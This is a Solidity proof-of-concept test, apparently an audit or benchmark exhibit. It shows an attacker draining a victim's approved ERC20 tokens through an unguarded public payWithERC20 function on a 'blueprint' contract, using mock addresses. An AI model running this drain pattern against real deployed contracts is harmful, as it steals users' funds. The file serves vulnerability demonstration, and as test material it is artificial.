// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L04b2_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin setup: enable payment token and set cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has tokens and approves blueprint (normal setup)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates an agent (normal use)
        bytes32 pid = keccak256("victim-project");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "https://server", address(mockToken));

        // Attacker drains victim via public payWithERC20
        uint256 victimBal = mockToken.balanceOf(VICTIM);
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), victimBal, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), victimBal, "attacker should have drained victim");
    }
}
